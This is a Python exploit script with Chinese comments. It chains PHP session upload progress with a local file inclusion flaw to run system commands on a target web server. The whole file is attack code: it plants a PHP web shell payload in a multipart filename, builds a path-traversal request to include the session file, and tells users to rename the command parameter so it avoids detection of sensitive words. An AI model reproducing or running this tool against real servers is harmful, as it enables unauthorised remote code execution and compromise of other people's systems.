#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import argparse
import random
import string
import sys
import requests
from urllib.parse import quote

# 禁用 requests 的警告输出
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


def generate_sid(length=26):
    """生成随机 Session ID (默认26位小写字母+数字)"""
    return ''.join(random.choices(string.ascii_lowercase + string.digits, k=length))


def main():
    parser = argparse.ArgumentParser(
        description="Session Upload Progress 结合 LFI 的定制化工具 (针对 PHP)",
        formatter_class=argparse.RawTextHelpFormatter
    )

    # === 基础目标配置 ===
    parser.add_argument('--target', required=True, help='目标主机地址 (例: http://192.168.56.108)')
    parser.add_argument('--LFIFILE', required=True, help='存在 LFI 漏洞的文件名或路径 (例: vuln.php 或 /path/vuln.php)')

    # === LFI 相关定制 ===
    parser.add_argument('--lfi-param', required=True, help='LFI 漏洞接收文件路径的参数名 (例: page, file)')
    parser.add_argument('--depth', type=int, default=0, help='路径穿越层级 (例: 4 代表 ../../../../)')
    parser.add_argument('--session-dir', required=True,
                        help='目标服务器 Session 文件存放目录 (例: /tmp/sessions/ 或 var/lib/php/sessions)')

    # === 命令执行相关定制 ===
    parser.add_argument('--cmd-param', required=True, help='接收系统命令的自定义 GET 参数名 (避开 cmd 等敏感词)')
    parser.add_argument('--cmd', required=True, help='需要执行的系统命令 (例: whoami, id)')

    args = parser.parse_args()

    # 1. 拼接完整的目标 URL
    base_url = args.target.rstrip('/')
    lfi_file = args.LFIFILE.lstrip('/')
    target_url = f"{base_url}/{lfi_file}"

    # 2. 生成随机 Session ID
    sid = generate_sid()

    # 3. 构造 PHP 注入 Payload
    # 使用 die() 截断后续的序列化垃圾字符，只回显 ===RCE=== 后面的内容
    php_payload = f"<?php echo '===RCE==='; system($_GET['{args.cmd_param}']); die(); ?>"

    # 4. 构造 multipart/form-data 进行注入
    boundary = "----WebKitFormBoundary" + generate_sid()[:12]
    body = (
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="PHPSESSID"\r\n\r\n{sid}\r\n'
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="PHP_SESSION_UPLOAD_PROGRESS"\r\n\r\ninject\r\n'
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="file"; filename="{php_payload}"\r\n'
        f"Content-Type: application/octet-stream\r\n\r\nZ\r\n"
        f"--{boundary}--\r\n"
    ).encode('utf-8')

    headers = {
        'Content-Type': f'multipart/form-data; boundary={boundary}',
        'Cookie': f'PHPSESSID={sid}',
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)'
    }

    # 发送注入请求 (通常直接发给漏洞页面即可触发 upload_progress)
    try:
        requests.post(target_url, data=body, headers=headers, timeout=5, verify=False)
    except requests.exceptions.RequestException as e:
        print(f"[-] 注入请求失败: {e}")
        sys.exit(1)

    # 5. 构造 LFI 触发路径
    # 拼接 ../ 层级
    traversal = "../" * args.depth
    # 处理 session 目录前后的斜杠，防止拼接错误
    session_dir = args.session_dir.strip('/')
    # 最终目标文件路径：深度 + 目录 + sess_SID
    session_file_path = f"{traversal}{session_dir}/sess_{sid}"

    # 拼接最终的触发 URL 并 URL 编码
    # 格式：http://host/vuln.php?lfi-param=../../../../tmp/sessions/sess_xxx&cmd-param=whoami
    trigger_url = f"{target_url}?{args.lfi_param}={quote(session_file_path)}&{args.cmd_param}={quote(args.cmd)}"

    # 6. 发送触发请求并解析结果
    try:
        res = requests.get(trigger_url, timeout=5, verify=False)

        if '===RCE===' in res.text:
            # 截取 ===RCE=== 之后的内容，并防止后续可能有序列化数据污染
            output = res.text.split('===RCE===', 1)[1].strip()
            # 如果输出中包含了序列化结尾的 `|a:` 等特征，可以进一步切割（通常 die() 已经解决了）
            print(output)
        else:
            print("[-] 包含成功，但未执行命令。可能原因：Session 文件被清理（需并发竞争）或 Session 目录不对。")

    except requests.exceptions.RequestException as e:
        print(f"[-] 触发请求失败: {e}")


if __name__ == '__main__':
    main()